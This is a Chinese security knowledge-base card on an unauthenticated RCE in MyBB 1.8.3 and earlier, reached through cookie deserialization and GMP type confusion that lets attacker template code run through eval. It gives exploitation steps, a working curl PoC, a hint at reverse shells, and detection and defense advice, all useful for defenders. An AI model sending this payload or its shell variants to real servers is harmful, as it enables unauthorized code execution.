---
id: web-php-deserialization-mybb-cookie-forumread-gmp-template-eval-rce
title: MyBB <= 1.8.3 未授权 RCE：mybb[forumread] Cookie 直接反序列化，借 GMP 类型混淆改写第 5 个对象 $templates->cache 后模板 eval 注入
type: scenario
domain: web
path: web/php/deserialization
technique: mybb-cookie-forumread-unserialize-gmp-type-confusion-template-eval-rce
tags:
- mybb
- php
- deserialization
- type-confusion
- gmp
- cookie
- rce
- template-eval
cve: []
severity: high
confidence: medium
affected_versions: MyBB <= 1.8.3；配合 PHP 5.6 <= 5.6.11（DateInterval 变体，原文标记）
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1244
  verified_at: '2026-12-14T11:17:00+08:00'
  notes: 已对照原文核对：mybb[forumread] Cookie 直接 my_unserialize、init.php 第 5 个对象 $templates、templates->cache['index'] 注入与 index.php 模板 eval、curl PoC 载荷逐字一致；affected_versions 按原文 MyBB <= 1.8.3 + PHP 5.6 <= 5.6.11 设置，核对无误；原文无 CVE 编号，cve 留空正确。
url: /docs/web/php/deserialization/web-php-deserialization-mybb-cookie-forumread-gmp-template-eval-rce/
draft: false
kb_aliases:
- MyBB 1.8.3 RCE
- mybb[forumread] 反序列化
- my_unserialize Cookie
- templates->cache 属性注入
- 模板 eval 注入
- '{${phpinfo()}}'
---

# 一句话结论

MyBB <= 1.8.3 的 `index.php` 把客户端 Cookie `mybb[forumread]` 直接交给 `my_unserialize()` 反序列化；攻击者结合 PHP GMP 反序列化类型混淆，改写对象库中第 5 个对象——`init.php` 里第 5 个实例化的 `$templates`——的 `cache` 属性，把 `cache['index']` 设为含 `{${phpinfo()}}` 的模板串；MyBB 渲染首页时执行 `eval('$index = "'.$templates->get('index').'";')`，模板内容被拼进 eval 的双引号字符串，`{${...}}` 作为变量变量表达式求值，从而在未登录状态下执行任意 PHP 代码。

# 原理

- **未认证入口**：`index.php` 中 `if(isset($mybb->cookies['mybb']['forumread'])) { $forumsread = my_unserialize($mybb->cookies['mybb']['forumread']); }`——Cookie 内容完全由客户端控制，直接进入 `unserialize()`。
- **GMP 类型混淆原语**：`C:3:"GMP"` 的 Serializable 处理器可把对象库槽位 zval 改成整数，再经 `Z_OBJ_P` 选中对象库中的任意对象并用 `zend_hash_copy` 写入属性（详见 [[web-php-deserialization-gmp-unserialize-type-confusion-object-property-write]]）。载荷中的 `s:1:"5"` 指定对象库中值为 5 的槽位，即 `$templates` 对象。
- **对象库槽位可预测**：`inc/init.php` 依次实例化 `$error_handler`、`$maintimer`、`$mybb`、`$db`、`$templates` 等，`$templates = new templates;` 是第 5 个对象，句柄为 5；后续请求解析 Cookie 时对象库顺序一致，因此可以稳定命中。
- **属性注入点**：`templates` 类有 `public $cache = array();`，`get($title)` 返回 `$this->cache[$title]`。通过类型混淆把 `cache` 写成 `array('index' => '{${phpinfo()}}')` 后，`$templates->get('index')` 就返回攻击者的模板串。
- **执行点**：`index.php` 中 `eval('$index = "'.$templates->get('index').'";');`——模板内容被直接拼进 `eval` 的双引号字符串。`{${phpinfo()}}` 在双引号上下文中按变量变量（`${...}`）求值，`phpinfo()` 被调用；替换为任意 PHP 代码即 RCE。
- **DateInterval 配合**：`O:12:"DateInterval":1:{s:1:"y";R:2;}` 引用 GMP 对象；PHP 5.6 <= 5.6.11 的 `DateInterval::__wakeup()` 用 `convert_to_long()` 处理 `y`，触发 `gmp_cast_object()` 把 GMP 对象转成整数 ZVAL，完成「整数槽位选择」这一步。

# 触发条件

- MyBB <= 1.8.3（该版本对 Cookie 直接反序列化）。
- PHP 5.6 <= 5.6.11（DateInterval 变体所需；GMP 处理器缺陷本身影响 PHP 5.6 < 5.6.30），且启用 GMP 扩展。
- 目标首页 `index.php` 可访问，攻击者能设置 `mybb[forumread]` Cookie（无需登录）。
- 对象库创建顺序与原文一致（`$templates` 为第 5 个对象）；不同插件可能改变顺序，需按目标调整槽位值。

# 利用步骤

1. 确认目标为 MyBB <= 1.8.3、PHP 5.6 <= 5.6.11 且加载 GMP 扩展。
2. 构造 GMP 载荷：指定对象库槽位 5，属性数组含 `cache => ['index' => '{${phpinfo()}}']`，并用 DateInterval 的 `y` 引用 GMP 对象触发整数转换。
3. 对载荷做 URL 编码，放入 Cookie `mybb[forumread]`。
4. 用 curl/浏览器请求 MyBB 首页，触发反序列化 → `$templates->cache['index']` 被写入 → 模板 `eval` 执行 `phpinfo()`。
5. 把 `phpinfo()` 换成实际代码（如 `system($_GET[1])` 需要另行注入可访问的参数，或直接写文件/反弹 shell），完成 RCE。

# PoC

原文 curl PoC（未登录，直接打首页）：

```bash
curl --cookie 'mybb[forumread]=a:1:{i:0%3bC:3:"GMP":106:{s:1:"5"%3ba:2:{s:5:"cache"%3ba:1:{s:5:"index"%3bs:14:"{${phpinfo()}}"%3b}i:0%3bO:12:"DateInterval":1:{s:1:"y"%3bR:2%3b}}}}' http://127.0.0.1/mybb/
```

载荷解码后的结构：

```text
a:1:{i:0;C:3:"GMP":106:{
  s:1:"5";                         # 选中对象库槽位 5 = $templates
  a:2:{
    s:5:"cache";a:1:{s:5:"index";s:14:"{${phpinfo()}}";}
    i:0;O:12:"DateInterval":1:{s:1:"y";R:2;}
  }
}}
```

# 变体与关联

- 底层原语卡：[[web-php-deserialization-gmp-unserialize-type-confusion-object-property-write]]（GMP 类型混淆与 DateInterval 组合的机制与独立 PoC）。
- 变体：目标对象不限于 `$templates`——只要对象库槽位可预测且属性被后续逻辑信任，可改写 `$mybb`、`$db` 等对象属性，造成 XSS、SQL 注入等不同后果。
- 变体：若插件改变了 `init.php` 的对象创建顺序，槽位值需相应调整；也可用其他会把 GMP 对象转成整数的魔术方法/强转触发。
- 关联：其他 Cookie 反序列化入口卡（如 OkayCMS、通达 OA、小说 CMS 等）与本卡同属「客户端 Cookie 直接 unserialize」模式；MyBB 后台 uploadspath 相关卡为另一类链。
- 边界：修复版本已不再对 Cookie 直接反序列化；PHP 升级后 GMP/DateInterval 组合失效。

# 检测与防御

- 防御：升级 MyBB 到修复版本；不要对 Cookie/请求数据直接 `unserialize()`，改用 JSON 或签名+白名单格式；升级 PHP、不使用 GMP 时禁用 `ext/gmp`。
- 检测：WAF/日志匹配 Cookie 中出现 `C:3:"GMP"`、`DateInterval`、`R:2` 等序列化特征；监控未登录请求携带超长 `mybb[forumread]` Cookie。
- 加固：模板 `eval` 属于危险设计，尽量改为编译/缓存到文件并校验来源；对模板缓存对象属性做完整性校验。
